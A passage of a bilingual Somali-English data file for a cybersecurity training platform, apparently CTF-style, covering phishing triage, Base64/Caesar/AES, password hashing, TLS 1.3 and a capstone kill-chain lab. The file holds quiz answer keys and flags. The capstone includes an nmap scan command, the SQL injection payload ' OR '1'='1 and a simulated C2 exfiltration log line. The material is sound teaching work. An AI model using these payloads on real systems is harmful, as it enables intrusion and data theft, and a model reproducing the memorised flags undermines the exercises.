            en: 'Real-world defense enforces: (1) Microsoft Office policies blocking macros from internet-originated files (Mark-of-the-Web), (2) Secure Email Gateway rules stripping dangerous extensions (.exe, .scr, unverified .docm) and detonating unknown files in sandboxes, and (3) verifying SHA-256 hashes before releasing legitimate PDFs.',
          },
        },
      ],
      questions: [
        {
          id: 'q-mail-3',
          prompt: {
            so: 'Kordhintee (File Extension) Microsoft Word ah ayaa wadata VBA Macros oo inta badan lagu faafiyo malware?',
            en: 'Which Microsoft Word file extension supports embedded executable VBA macros?',
          },
          placeholder: { so: '.____', en: '.____' },
          acceptedAnswers: ['.docm', 'docm'],
          hint: {
            so: 'Fiiri Tallaabada 1: faylasha leh .____ waxay wataan VBA Macros.',
            en: 'Check Step 1: files ending in .____ contain executable macros.',
          },
          xpReward: 15,
        },
      ],
    },
    {
      id: 'mail-task-4',
      taskNumber: 4,
      title: {
        so: 'Kala Saar 5-ta Iimeel ee Inbox-ka & Gudbi Calanka',
        en: 'Triage All 5 Inbox Messages & Submit the Flag',
      },
      summary: {
        so: 'Baar dhammaan 5-ta iimeel ee ku jira Inbox-ka midigta ku yaalla adigoo eegaya Headers, Link URLs, iyo Attachments si aad u calaamadiso Phishing ama Safe.',
        en: 'Audit all 5 corporate emails in the dark Inbox Simulator on the right by inspecting SMTP headers, hovering over links, and verifying attachments to unlock the forensic flag.',
      },
      diagramType: 'phishing',
      steps: [
        {
          stepNumber: 1,
          title: {
            so: 'Hubi Headers-ka SMTP & Reply-To',
            en: 'Step 1 — Switch Between Rendered View and SMTP Headers',
          },
          body: {
            so: 'Dooro iimeel kasta oo ku jira liiska bidix ee Inbox-ka, guji "SMTP Headers" si aad u hubiso SPF, DKIM, DMARC, iyo Return-Path.',
            en: 'Select each message in the Corporate Mail Gateway queue on the right and toggle "SMTP Headers" to inspect SPF, DKIM, DMARC, and Reply-To alignment.',
          },
        },
        {
          stepNumber: 2,
          title: {
            so: 'Dul Istaag Link-yada & Eeg Lifaaqyada',
            en: 'Step 2 — Hover Links & Inspect Attachment Extensions/Hashes',
          },
          body: {
            so: 'Haddii iimeelku leeyahay badhan ama link, dul istaag si aad u aragto domain-ka dhabta ah. Haddii uu wato lifaaq, eeg kordhinta (.docm / .pdf) iyo SHA-256.',
            en: 'Hover your cursor over embedded links to reveal typosquatted URLs in the status bar, and verify attachment extensions and SHA-256 reputation.',
          },
        },
        {
          stepNumber: 3,
          title: {
            so: 'Gaar Saxnaan 5/5 si uu u Furmo Calanka',
            en: 'Step 3 — Quarantine Phishing & Release Safe Mail (5/5)',
          },
          body: {
            so: 'Guji "Quarantine Phishing" iimeelaha khatarta ah iyo "Release Safe Mail" kuwa saxda ah. Markaad gaarto 5/5, calanka GAASHAAN{...} wuxuu ka soo baxayaa dusha sare ee Inbox-ka.',
            en: 'Click "Quarantine" on malicious lures and "Release" on legitimate corporate mail. Once 5/5 are accurate, the GAASHAAN{...} flag banner unlocks automatically.',
          },
        },
      ],
      questions: [
        {
          id: 'q-mail-flag',
          prompt: {
            so: 'Waa maxay calanka GAASHAAN{...} ee soo baxa marka aad kala saarto dhammaan 5-ta iimeel?',
            en: 'What is the forensic flag unlocked after classifying all 5 inbox emails accurately?',
          },
          placeholder: {
            so: 'GAASHAAN{______________________}',
            en: 'GAASHAAN{______________________}',
          },
          acceptedAnswers: ['GAASHAAN{ph1sh_h34d3r_d3t3ct1v3}'],
          hint: {
            so: 'Kala saar dhammaan 5-ta iimeel ee ku jira Inbox-ka midigta adigoo eegaya Headers iyo URLs.',
            en: 'Classify all 5 messages in the Inbox Simulator on the right using SMTP headers and URL hover inspection.',
          },
          xpReward: 100,
          isFlagQuestion: true,
        },
      ],
      includesFlagBox: true,
    },
  ],

  crypto: [
    {
      id: 'crypto-task-1',
      taskNumber: 1,
      title: {
        so: 'Farqiga Encoding (Base64/Hex) iyo Sirta (Encryption)',
        en: 'Encoding (Base64 & Hex) vs. Encryption',
      },
      summary: {
        so: 'Baro waxa ay yihiin Encoding iyo Encryption, sababta aan Base64/Hex loogu ilaalin karin sirta shirkadda, iyo sida loo adeegsado sir dhab ah.',
        en: 'Understand the fundamental difference between data encoding (Base64/Hex) and cryptographic encryption, why attackers love hiding commands in Base64, and how to defend properly.',
      },
      diagramType: 'crypto',
      steps: [
        {
          stepNumber: 1,
          title: {
            so: 'Waa maxay Encoding (Base64 & Hexadecimal)?',
            en: 'What It Is: Data Representation Without a Secret Key',
          },
          body: {
            so: 'Encoding waa hab xogta (binary bytes) loogu beddelo qaab qoraal ASCII ah si ay nidaamyadu isugu gudbin karaan iyadoo aanay xogtu kharribmin (sida dirista sawir ama kood gudaha JSON/HTTP). Base64 iyo Hexadecimal ma adeegsadaan wax fure sir ah (Secret Key), taasoo ka dhigan in qof kasta uu isla markiiba dib u furi karo (Decode).',
            en: 'Encoding transforms binary data into safe ASCII characters (such as Base64 A-Za-z0-9+/= or Hex 0-9a-f) so transport protocols do not corrupt bytes. Neither Base64 nor Hex uses a secret key—anyone who sees an encoded string can decode it instantly.',
          },
        },
        {
          stepNumber: 2,
          title: {
            so: 'Sababta ay u Dhacdo Halista: Qarinta Koodka Malware & Sirta Khamaarka ah',
            en: 'Why It Happens: Mistaking Obfuscation for Security',
          },
          body: {
            so: 'Labo dhibaato ayaa dhaca nolosha dhabta ah: (1) Barnaamij-sameeyayaasha aan khibradda lahayn waxay password-yada ama API keys ku qariyaan Base64 iyagoo moodaya inay sir tahay ("Security by obscurity"), kadibna weeraryahanadu way furaan. (2) Weeraryahannadu waxay amarada PowerShell ama C2 payloads ku qariyaan Base64/Hex si ay uga dhuuntaan baaritaanka degdegga ah ee logs-ka.',
            en: 'Two common failures occur in practice: (1) developers store API tokens or secrets in Base64 thinking it protects them, only for attackers to decode them trivially; and (2) threat actors wrap PowerShell downloaders or C2 flags in Base64/Hex to evade naive keyword filters in security logs.',
          },
        },
        {
          stepNumber: 3,
          title: {
            so: 'Sida Dhabta ah ee Loo Difaaco: Authenticated Encryption & Log Decoding',
            en: 'How to Defend: True Encryption & Automated Log Decoding',
          },
          body: {
            so: 'Si aad u ilaaliso sirta: (1) Weligaa ha ku kaydin password ama token Base64/Hex ahaan—mar walba adeegso Authenticated Encryption (sida AES-256-GCM) oo leh fure qarsoon oo ku jira KMS/Vault. (2) Dhanka Blue Team-ka, u sheeg SIEM-kaaga inuu si toos ah u furo (Decode) Base64/Hex-ka soo baxa logs-ka si loo arko amarada qarsoon.',
            en: 'In production systems: (1) never rely on Base64 or Hex for confidentiality—always use authenticated encryption like AES-256-GCM with keys stored in a hardware KMS/Vault; and (2) configure SIEM ingestion pipelines to automatically flag and decode suspicious Base64/Hex command-line blobs.',
          },
        },
      ],
      comparisonTable: {
        headers: [
          { so: 'Farsamada', en: 'Mechanism' },
          { so: 'Furitaan & Ujeeddo', en: 'Reversibility & Key Usage' },
        ],
        rows: [
          {
            label: { so: 'Base64 / Hex', en: 'Base64 / Hex' },
            description: {
              so: 'Encoding — Fure ma leh; isla markiiba waa la furi karaa (Decode).',
              en: 'Encoding — No key used; anyone can decode back to original text.',
            },
          },
          {
            label: { so: 'Caesar Cipher', en: 'Caesar Cipher' },
            description: {
              so: 'Wareejin xarfo ah (Shift 0–25) — si fudud loogu jebin karo tijaabo.',
              en: 'Classical substitution cipher shifting letters by 0–25 positions.',
            },
          },
          {
            label: { so: 'AES-256-GCM', en: 'AES-256-GCM' },
            description: {
              so: 'Sir casri ah (Authenticated Encryption) oo u baahan fure 256-bit ah.',
              en: 'Modern authenticated encryption requiring a secret 256-bit key + IV.',
            },
          },
        ],
      },
      questions: [
        {
          id: 'q-crypto-1',
          prompt: {
            so: 'Run ama Been — Base64 ma sir ammaan ah oo u baahan fure qarsoon? (Qor: false ama been)',
            en: 'True or False — Base64 is a secure encryption algorithm requiring a secret key.',
          },
          placeholder: { so: '_____', en: '_____' },
          acceptedAnswers: ['false', 'been', 'maya', 'no'],
          hint: {
            so: 'Fiiri jadwalka sare safka koowaad: Base64 fure ma leh.',
            en: 'Check row 1 in the table above: Base64 uses no secret key.',
          },
          xpReward: 15,
        },
      ],
    },
    {
      id: 'crypto-task-2',
      taskNumber: 2,
      title: {
        so: 'Caesar Cipher & WebCrypto AES-256-GCM',
        en: 'Classical Caesar Ciphers & Modern AES-GCM',
      },
      summary: {
        so: 'Kala saar sababta Caesar Cipher uu ilbiriqsiyo gudahood u jabo iyo sida AES-256-GCM oo wata 96-bit IV u ilaaliyo sirta iyo saxnaanta xogta.',
        en: 'Compare why classical substitution ciphers break via brute force in milliseconds against why modern AES-256-GCM with unique nonces provides confidentiality and tamper detection.',
      },
      diagramType: 'crypto',
      steps: [
        {
          stepNumber: 1,
          title: {
            so: 'Waa maxay Caesar Cipher vs. AES-256-GCM?',
            en: 'What It Is: Substitution Ciphers vs. AEAD Block Ciphers',
          },
          body: {
            so: 'Caesar Cipher waa hab sirayn qadiimi ah oo xaraf kasta u wareejiya tiro go’an (tusaale Shift +3: G waxay noqotaa J). Dhanka kale, AES-256-GCM waa heerka caalamiga ah ee sirta casriga ah (Authenticated Encryption with Associated Data), oo adeegsada fure 256-bit ah iyo IV/Nonce gaar ah si qoraal isku mid ahi mar walba u soo saaro natiijo sir ah oo kala duwan.',
            en: 'A Caesar Cipher shifts each letter of the alphabet by a fixed offset (e.g., +3 turns A into D). By contrast, AES-256-GCM is a modern Authenticated Encryption (AEAD) cipher using a 256-bit secret key and a random 96-bit IV/nonce to guarantee both secrecy and integrity verification.',
          },
        },
        {
          stepNumber: 2,
          title: {
            so: 'Sababta ay u Dhacaan Jebinta Ciphers & IV Reuse',
            en: 'Why It Happens: Tiny Keyspaces & Nonce Reuse Mistakes',
          },
          body: {
            so: 'Caesar Cipher wuxuu leeyahay oo keliya 26 fure oo suurtogal ah (alifbeetada Ingiriiska), sidaas darteed kombuyuutarku wuxuu tijaabiyaa dhammaan 26-ka ilbiriqsiyo gudahood. Xitaa AES-GCM haddii barnaamij-sameeyuhu dib u isticmaalo isla IV-ga marar badan isagoo adeegsanaya hal fure, weeraryahannadu waxay soo saari karaan furaha xaqiijinta (GHASH key) waxayna beddeli karaan xogta.',
            en: 'Because the English alphabet only has 26 letters, Caesar ciphers have a tiny keyspace of 26 shifts—making brute-forcing trivial. Even with strong AES-256-GCM, reusing the same 96-bit IV twice under the same key catastrophically leaks XOR plaintexts and breaks authentication.',
          },
        },
        {
          stepNumber: 3,
          title: {
            so: 'Sida Dhabta ah ee Loo Difaaco: CSPRNG Nonces & Standard WebCrypto',
            en: 'How to Defend: Fresh Random IVs & Vetted Crypto Libraries',
          },
          body: {
            so: 'Nolosha dhabta ah: (1) Weligaa ha dhisin algorithm sirayn oo adiga kuu gaar ah ("Don’t roll your own crypto")—isticmaal maktabado la hubiyay sida WebCrypto API, OpenSSL, ama libsodium. (2) Mar walba u samee 96-bit IV cusub oo random ah (crypto.getRandomValues) fariin kasta oo AES-GCM ah oo la siro.',
            en: 'Real-world defense mandates: (1) never invent custom cryptography—use vetted standard primitives such as AES-256-GCM or ChaCha20-Poly1305 via WebCrypto or libsodium; and (2) always generate a fresh cryptographically random 96-bit IV per encryption operation.',
          },
        },
      ],
      questions: [
        {
          id: 'q-crypto-2',
          prompt: {
            so: 'Imisa fure (Shift) oo kala duwan ayaa ku jira alifbeetada Ingiriiska ee Caesar Cipher?',
            en: 'How many total possible letter shifts exist in an English Caesar cipher?',
          },
          placeholder: { so: '__', en: '__' },
          acceptedAnswers: ['26'],
          hint: {
            so: 'Tirada xarfaha alifbeetada Ingiriiska (ku qoran Tallaabada 2).',
            en: 'Total letters in the English alphabet (stated in Step 2).',
          },
          xpReward: 15,
        },
      ],
    },
    {
      id: 'crypto-task-3',
      taskNumber: 3,
      title: {
        so: 'Jebinta Hash-yada (MD5/SHA-1) & TLS 1.3 Handshake',
        en: 'Weak Password Hashing vs. Argon2id & TLS 1.3',
      },
      summary: {
        so: 'Sababta unsalted MD5/SHA-1 u fashilmaan marka database la xado, doorka Salt iyo Argon2id, iyo sida TLS 1.3 (1-RTT) u dhisto xiriir sir ah internet-ka.',
        en: 'Learn why fast unsalted password hashes fall to dictionary cracking, how memory-hard Argon2id + random salts protect users, and how TLS 1.3 establishes forward-secret HTTPS sessions.',
      },
      diagramType: 'crypto',
      steps: [
        {
          stepNumber: 1,
          title: {
            so: 'Waa maxay Cryptographic Hashing & TLS 1.3?',
            en: 'What It Is: One-Way Password Hashes & Encrypted Transport',
          },
          body: {
            so: 'Hashing waa hab hal dhinac ah (One-Way) oo password-ka u beddela farriin go’an oo aan dib loo furin. Dhanka kale, TLS 1.3 waa hab-maamuuska qarsoodiga ah ee HTTPS ee xaqiijiya aqoonsiga server-ka (X.509 Certificate) isla markaana dhexmara client iyo server iyadoo la adeegsanayo ECDHE key exchange si loo dhiso xiriir sir ah hal wareeg (1-RTT) gudahood.',
            en: 'Password hashing computes a one-way digest stored instead of plaintext passwords. Meanwhile, TLS 1.3 is the modern transport security protocol behind HTTPS, using ephemeral ECDHE key exchange and X.509 certificates to establish forward-secret AES-GCM encrypted channels in a single round-trip (1-RTT).',
          },
        },
        {
          stepNumber: 2,
          title: {
            so: 'Sababta ay u Dhacdo: Unsalted MD5/SHA-1 & Dictionary Attacks',
            en: 'Why It Happens: Fast Unsalted Hashes Fall to GPU Wordlists',
          },
          body: {
            so: 'MD5 iyo SHA-1 waxaa loo dhisay inay aad u dheereeyaan. Haddii database la jabsado iyagoo ku kaydsan MD5 bilaa Salt ah, GPUs casri ahi waxay tijaabin karaan balaayiin password ilbiriqsigii iyagoo adeegsanaya Dictionary Attacks (sida rockyou.txt), iyagoo isla markiiba hela password-yada daciifka ah.',
            en: 'MD5 and SHA-1 were engineered for raw speed—not password storage. If an attacker dumps an unsalted MD5 user table, modern GPUs test billions of dictionary passwords per second, cracking weak or reused credentials almost instantaneously.',
          },
        },
        {
          stepNumber: 3,
          title: {
            so: 'Sida Dhabta ah ee Loo Difaaco: Argon2id + Unique Salt + TLS 1.3',
            en: 'How to Defend: Memory-Hard Argon2id & Forward-Secret TLS 1.3',
          },
          body: {
            so: 'Nolosha dhabta ah: (1) U adeegso kaydinta password-yada algorithm-yada gaabiyaha ah ee memory-hard sida Argon2id (ama bcrypt) oo leh Salt u gaar ah isticmaale kasta si loo jebiyo Rainbow Tables. (2) Ku xaddid server-rada web-ka TLS 1.3 oo leh Forward Secrecy si xitaa haddii furaha server-ka la xado mustaqbalka aan loo furi karin xogtii hore.',
            en: 'Real-world defense requires: (1) storing passwords exclusively with memory-hard Key Derivation Functions like Argon2id (or bcrypt) paired with a unique cryptographic salt per user, and (2) enforcing TLS 1.3 with ECDHE Perfect Forward Secrecy so past HTTPS captures remain undecryptable even if long-term keys are later compromised.',
          },
        },
      ],
      questions: [
        {
          id: 'q-crypto-3',
          prompt: {
            so: 'Waa maxay KDF-ga casriga ah ee lagula taliyo kaydinta password-yada halkii MD5 laga isticmaali lahaa?',
            en: 'Which memory-hard KDF is recommended for password storage instead of MD5?',
          },
          placeholder: { so: '________', en: '________' },
          acceptedAnswers: ['argon2id', 'argon2', 'bcrypt'],
          hint: {
            so: 'Eeg Tallaabada 3: isticmaal A______d.',
            en: 'Check Step 3: memory-hard A______d.',
          },
          xpReward: 15,
        },
      ],
    },
    {
      id: 'crypto-task-4',
      taskNumber: 4,
      title: {
        so: 'Fur Base64, Hex, Caesar & Gudbi Calanka',
        en: 'Decode Payloads, Crack Hashes & Submit Flag',
      },
      summary: {
        so: 'Adeegso Cryptography Workbench-ka midigta ku yaalla si aad u furto C2 payload-ka Base64/Hex/Caesar, u jebiso hash daciif ah, u sirayso AES-GCM, una gudbiso calanka.',
        en: 'Use the dark Cryptography Workbench on the right to decode the intercepted Base64/Hex/Caesar payload, run a dictionary hash attack, encrypt with WebCrypto AES-GCM, and check the flag.',
      },
      diagramType: 'crypto',
      steps: [
        {
          stepNumber: 1,
          title: {
            so: 'Fur Payloads-ka Base64, Hex, ama Caesar Shift +3',
            en: 'Step 1 — Decode Intercepted Base64, Hex, or Caesar Cipher',
          },
          body: {
            so: 'Tab-ka koowaad ee Workbench-ka midig, guji "Decode Base64" ama "Decode Hex" (ama u dhig Caesar Shift 3) si aad u soo saarto calanka qarsoon ee GAASHAAN{...}.',
            en: 'In the Ciphers & AES tab on the right, click Decode Base64, Decode Hex, or adjust Caesar Shift to 3 to reveal the GAASHAAN{...} flag.',
          },
        },
        {
          stepNumber: 2,
          title: {
            so: 'Tijaabi WebCrypto AES-256-GCM & Dictionary Hash Cracker',
            en: 'Step 2 — Encrypt with AES-256-GCM & Crack Weak Hash',
          },
          body: {
            so: 'Guji "Encrypt with AES-256-GCM" si aad u aragto IV-ga iyo ciphertext-ka, kadibna u gudub tab-ka Hashing si aad u jebiso MD5/SHA-1 adigoo adeegsanaya wordlist-ka.',
            en: 'Run live WebCrypto AES-256-GCM encryption, then switch to the Hashing tab and launch the Dictionary Attack against the leaked unsalted hashes.',
          },
        },
        {
          stepNumber: 3,
          title: {
            so: 'Dhameystir TLS 1.3 Handshake Simulator',
            en: 'Step 3 — Step Through All 4 Stages of TLS 1.3 Handshake',
          },
          body: {
            so: 'Tab-ka TLS 1.3, ku soco dhammaan 4-ta tallaabo laga bilaabo ClientHello ilaa Application Data si aad u dhammaystirto dhammaan hadafyada cryptography.',
            en: 'Advance through all 4 stages in the TLS 1.3 tab from ClientHello to encrypted Application Data, then submit the uncovered flag below.',
          },
        },
      ],
      questions: [
        {
          id: 'q-crypto-flag',
          prompt: {
            so: 'Waa maxay calanka GAASHAAN{...} ee soo baxa marka aad furto Base64, Hex, ama Caesar Shift 3?',
            en: 'What is the GAASHAAN{...} flag revealed by decoding the Base64, Hex, or Caesar payload?',
          },
          placeholder: {
            so: 'GAASHAAN{_______________________}',
            en: 'GAASHAAN{_______________________}',
          },
          acceptedAnswers: ['GAASHAAN{cr7pt0_c43s4r_h3x_br34k}'],
          hint: {
            so: 'Gudaha Workbench-ka midig, guji badhanka "Decode Base64".',
            en: 'Click the Decode Base64 button inside the Cryptography Workbench on the right.',
          },
          xpReward: 100,
          isFlagQuestion: true,
        },
      ],
      includesFlagBox: true,
    },
  ],

  capstone: [
    {
      id: 'cap-task-1',
      taskNumber: 1,
      title: {
        so: 'Marxaladda 1: Baaritaanka Nmap ee Mashiinka Boss-ka',
        en: 'Phase 1: Boss Machine Reconnaissance (Nmap)',
      },
      summary: {
        so: 'Bilow howlgalka ugu dambeeya ee Operation Blackout adigoo fahmaya qaab-dhismeedka Attack Chain-ka iyo sida Nmap u soo bandhigo adeegyada ku yaalla titan-core-01 (10.10.9.50).',
        en: 'Begin Operation Blackout by learning how full-scope engagements combine external reconnaissance with service mapping against the target machine titan-core-01 (10.10.9.50).',
      },
      diagramType: 'capstone',
      steps: [
        {
          stepNumber: 1,
          title: {
            so: 'Waa maxay Cyber Kill-Chain & Operation Blackout?',
            en: 'What It Is: Multi-Stage Red & Blue Team Engagement',
          },
          body: {
            so: 'Weerarrada dhabta ah ma ku eka hal khalad oo keliya; waa silsilad tallaabooyin isku xiran (Kill-Chain) oo ka bilaabata helitaanka port-yada (Recon), u gudubta jabsiga web-ka (Exploitation), kadibna laga difaaco xatooyada xogta (SIEM Containment). Mashiinka titan-core-01 (10.10.9.50) wuxuu isku daraa dhammaan xirfadahaas.',
            en: 'Real-world incidents rarely stop at one bug—they unfold as a multi-stage kill-chain combining discovery, exploitation, credential extraction, and defensive containment. Operation Blackout challenges you to execute and defend the complete chain on titan-core-01 (10.10.9.50).',
          },
        },
        {
          stepNumber: 2,
          title: {
            so: 'Sababta & Sida Weerarku u Bilaabmo: Exposed Port 8080',
            en: 'Why It Happens: Unmonitored Development Ports Exposed on Titan Core',
          },
          body: {
            so: 'Marka aad ku oroddo "nmap -sV 10.10.9.50", waxaad ogaanaysaa in inkasta oo SSH (Port 22) uu xiran yahay oo adeegsado Key-Only auth, haddana Port 8080 uu furan yahay oo uu ku shaqaynayo adeegga Titan Portal Node.js oo leh endpoint aan la hubin (/api/vault).',
            en: 'Running "nmap -sV 10.10.9.50" shows that while SSH (Port 22) enforces key-only auth, an internal-style Node.js service called Titan Portal is exposed on TCP Port 8080 with an unhardened /api/vault database route.',
          },
          codeSnippet: 'nmap -sV 10.10.9.50',
        },
        {
          stepNumber: 3,
          title: {
            so: 'Sida Dhabta ah ee Loo Difaaco: Periodic External Scans & Egress Controls',
            en: 'How to Defend: Continuous Attack Surface Monitoring',
          },
          body: {
            so: 'Nolosha dhabta ah, kooxaha Blue Team waxay toddobaad walba sameeyaan sawirid Nmap ah oo ay ku hubinayaan mashiinnadooda (External Attack Surface Management) si loo xiro port kasta oo tijaabo ah (sida 8080) ka hor intaanay weeraryahannadu helin.',
            en: 'In production operations, Blue Teams run automated external Nmap sweeps weekly (Attack Surface Management) to detect and bind non-standard development ports like 8080 to localhost or internal VPNs before attackers discover them.',
          },
        },
      ],
      comparisonTable: {
        headers: [
          { so: 'Marxaladda Howlgalka', en: 'Boss Kill-Chain Phase' },
          { so: 'Hadafka & Xalka', en: 'Objective & Required Action' },
        ],
        rows: [
          {
            label: { so: '01. Nmap Recon', en: '01. Nmap Recon' },
            description: {
              so: 'Ku baar 10.10.9.50 si aad u hesho Port 8080.',
              en: 'Scan 10.10.9.50 to locate open Port 8080.',
            },
          },
          {
            label: { so: '02. Web SQLi', en: '02. Web SQLi' },
            description: {
              so: "Ku jebi /api/vault adigoo adeegsanaya `' OR '1'='1`.",
              en: "Exploit /api/vault with `' OR '1'='1` to dump vault rows.",
            },
          },
          {
            label: { so: '03. Hidden Flag', en: '03. Hidden Flag' },
            description: {
              so: 'Xaqiiji calanka sirta ah ee admin_root.',
              en: 'Verify the extracted admin_root GAASHAAN{...} flag.',
            },
          },
          {
            label: { so: '04. SIEM Block', en: '04. SIEM Block' },
            description: {
              so: 'Ku xannib IP-ga dibadda ah ee C2 (198.51.100.77).',
              en: 'Deploy a Firewall BLOCK against external C2 198.51.100.77.',
            },
          },
        ],
      },
      questions: [
        {
          id: 'q-cap-1',
          prompt: {
            so: 'Waa maxay IP-ga mashiinka Boss-ka (titan-core-01) ee aad ku baarayso Nmap?',
            en: 'What is the IP address of the Final Boss machine (titan-core-01)?',
          },
          placeholder: { so: '__.__._.__', en: '__.__._.__' },
          acceptedAnswers: ['10.10.9.50'],
          hint: {
            so: 'Eeg Tallaabada 2: nmap -sV 10.10.9.__.',
            en: 'Check Step 2: nmap -sV 10.10.9.__.',
          },
          xpReward: 20,
        },
      ],
    },
    {
      id: 'cap-task-2',
      taskNumber: 2,
      title: {
        so: 'Marxaladda 2: Jabsiga Titan Portal (:8080) SQL Injection',
        en: 'Phase 2: Exploiting Titan Portal (:8080) via SQLi',
      },
      summary: {
        so: 'Faham sida jilicsanaanta SQL Injection ee Port 8080 ay u soo saarto xogta sirta ah ee admin_root iyo xogta weerarka socda ee soc_relay.',
        en: 'Learn how the unparameterized /api/vault lookup on Port 8080 exposes both privileged administrator secrets and telemetry pointing to an active C2 exfiltration channel.',
      },
      diagramType: 'sqli',
      steps: [
        {
          stepNumber: 1,
          title: {
            so: 'Waa maxay Daldaloolka /api/vault ee Titan Portal?',
            en: 'What It Is: Unhardened Vault Lookup Endpoint on Port 8080',
          },
          body: {
            so: 'Titan Portal wuxuu bixiyaa endpoint lagu raadiyo kaydka (/api/vault) kaasoo si toos ah ugu xiran database-ka gudaha. Maadaama aan loo isticmaalin Parameterized Query, xog kasta oo la geliyo waxay beddeli kartaa amarka database-ka.',
            en: 'Titan Portal exposes a vault query endpoint (/api/vault) wired directly to a backend SQL table. Because user parameters are concatenated directly into the query string, SQL syntax payloads gain full read access to every row.',
          },
        },
        {
          stepNumber: 2,
          title: {
            so: 'Sababta & Sida Weerarku u Dhaco: Daabacaadda Miiska Vault',
            en: 'Why It Happens: Boolean Bypass Exposes Secrets & C2 Telemetry',
          },
          body: {
            so: 'Marka aad Marxaladda 2 ku qorto \' OR \'1\'=\'1, database-ku wuxuu soo celiyaa labada saf: safka 1-aad (admin_root) oo wata calanka sirta ah ee Boss-ka, iyo safka 2-aad (soc_relay) oo muujinaya IP-ga dibadda ah ee xogta lagu xadayo.',
            en: 'Submitting \' OR \'1\'=\'1 in Phase 2 dumps both vault rows: row 1 (admin_root) containing the Boss Flag, and row 2 (soc_relay) revealing the external attacker C2 IP receiving stolen archives.',
          },
        },
        {
          stepNumber: 3,
          title: {
            so: 'Sida Dhabta ah ee Loo Difaaco: Parameterization & Secret Vaults',
            en: 'How to Defend: Query Binding & Dedicated Secrets Managers',
          },
          body: {
            so: 'Nolosha dhabta ah, ha ku kaydin calamo, API keys, ama sirta root gudaha miisas ay bogagga web-ku akhrin karaan. Adeegso Parameterized Queries ($1), ku xir API-ga aqoonsi adag (JWT/RBAC), kuna kaydi sirta Vault gooni ah sida HashiCorp Vault.',
            en: 'Never store administrative secrets inside user-queryable web database tables. Enforce parameterized queries ($1), require strong role-based authentication on internal APIs, and store sensitive credentials in dedicated secrets managers (e.g., HashiCorp Vault or Cloud KMS).',
          },
        },
      ],
      questions: [
        {
          id: 'q-cap-2',
          prompt: {
            so: 'Port-kee TCP ah ayaa ku shaqeynaya adeegga jilicsan ee Titan Portal?',
            en: 'On which TCP port is the vulnerable Titan Portal service listening?',
          },
          placeholder: { so: '____', en: '____' },
          acceptedAnswers: ['8080', 'port 8080'],
          hint: {
            so: 'Eeg cinwaanka Task 2: Titan Portal (:____).',
            en: 'Look at the Task 2 title: Titan Portal (:____).',
          },
          xpReward: 20,
        },
      ],
    },
    {
      id: 'cap-task-3',
      taskNumber: 3,
      title: {
        so: 'Marxaladda 3 & 4: Xannibaadda IP-ga Weeraryahanka ee SIEM',
        en: 'Phase 4: Blocking Egress C2 Exfiltration in SIEM',
      },
      summary: {
        so: 'Baro sababta Egress Filtering uu muhiim ugu yahay joojinta xatooyada xogta (/vault_dump.tar.gz) iyo sida SIEM-ka looga xannibo IP-ga C2 (198.51.100.77).',
        en: 'Understand why outbound egress filtering is critical to stop active data theft (/vault_dump.tar.gz) and how to block the C2 server IP (198.51.100.77) in the capstone SIEM.',
      },
      diagramType: 'siem',
      steps: [
        {
          stepNumber: 1,
          title: {
            so: 'Waa maxay Egress Data Exfiltration?',
            en: 'What It Is: Unauthorized Outbound Transfers to External C2',
          },
          body: {
            so: 'Egress Exfiltration waa marka server la jabsaday uu xogta shirkadda (sida /vault_dump.tar.gz) dibadda ugu diro mashiin uu maamulo weeraryahanku (Command & Control Server). Inkasta oo shirkadaha badankoodu ilaaliyaan xogta soo galaysa (Inbound), inta badan waxay illaaween xakamaynta xogta baxaysa (Outbound/Egress).',
            en: 'Egress exfiltration occurs when a compromised internal server pushes sensitive archives (/vault_dump.tar.gz) outward to an attacker-controlled Command & Control (C2) host. Many teams filter inbound traffic heavily while leaving outbound Port 443 unrestricted.',
          },
        },
        {
          stepNumber: 2,
          title: {
            so: 'Sababta ay u Dhacdo: La-Socodka SIEM Alert Line-ka',
            en: 'Why It Happens: Tracing 10.10.9.50 → 198.51.100.77:443',
          },
          body: {
            so: 'Log-ga SIEM ee mashiinka Boss-ka wuxuu diiwaangeliyay: "10.10.9.50 → 198.51.100.77:443 EXFIL /vault_dump.tar.gz". Tani waxay caddeynaysaa in kaydka shirkadda si firfircoon loogu dirayo IP-ga dibadda ah ee 198.51.100.77.',
            en: 'The live SIEM alert reads "10.10.9.50 → 198.51.100.77:443 EXFIL /vault_dump.tar.gz", confirming active archive theft from titan-core-01 toward external C2 IP 198.51.100.77.',
          },
        },
        {
          stepNumber: 3,
          title: {
            so: 'Sida Dhabta ah ee Loo Difaaco: Strict Egress ACLs & TLS Inspection',
            en: 'How to Defend: Egress Allowlisting & Immediate IP Containment',
          },
          body: {
            so: 'Nolosha dhabta ah, server-rada kaydka (Vault DBs) waa inaanay marna lahaan internet outbound furan—kaliya waxay la hadli karaan IP-yo kooban (Egress Allowlist). Isla marka SIEM-ku soo saaro alert-ka xatooyada, ku xannib 198.51.100.77 adigoo adeegsanaya Firewall BLOCK, kadibna dib u beddel furayaasha sirta ee kaydka.',
            en: 'Production vault servers should never have unrestricted outbound internet access—enforce strict outbound allowlists, block 198.51.100.77 immediately at the firewall/proxy upon SIEM detection, and rotate all exposed database credentials.',
          },
        },
      ],
      questions: [
        {
          id: 'q-cap-3',
          prompt: {
            so: 'Waa maxay IP-ga C2 ee dibadda ah ee aad ku xannibayso SIEM-ka?',
            en: 'Which external attacker C2 IP must be blocked in the SIEM phase?',
          },
          placeholder: { so: '___.__.___.__', en: '___.__.___.__' },
          acceptedAnswers: ['198.51.100.77'],
          hint: {
            so: 'Eeg Tallaabada 2: 198.51.100.__.',
            en: 'Check Step 2: 198.51.100.__.',
          },
          xpReward: 20,
        },
      ],
    },
    {
      id: 'cap-task-4',
      taskNumber: 4,
      title: {
        so: 'Dhammaystirka Dagaalka Boss-ka & Gudbinta Calanka',
        en: 'Complete Operation Blackout & Submit Boss Flag',
      },
      summary: {
        so: 'Adeegso konsoolka Boss Machine-ka midigta ku yaalla si aad u marto dhammaan 4-ta marxaladood (Nmap → SQLi → Verify Flag → SIEM Block) una gudbiso calanka ugu dambeeya.',
        en: 'Complete all 4 sequential phases inside the dark Boss Machine console on the right—Recon, Titan Portal SQLi, Flag Verification, and SIEM Egress Containment—then submit the Boss Flag below.',
      },
      diagramType: 'capstone',
      steps: [
        {
          stepNumber: 1,
          title: {
            so: 'Marxaladda 1 & 2 — Nmap Scan & Titan Portal SQLi',
            en: 'Step 1 — Scan 10.10.9.50 and Exploit Port 8080 SQLi',
          },
          body: {
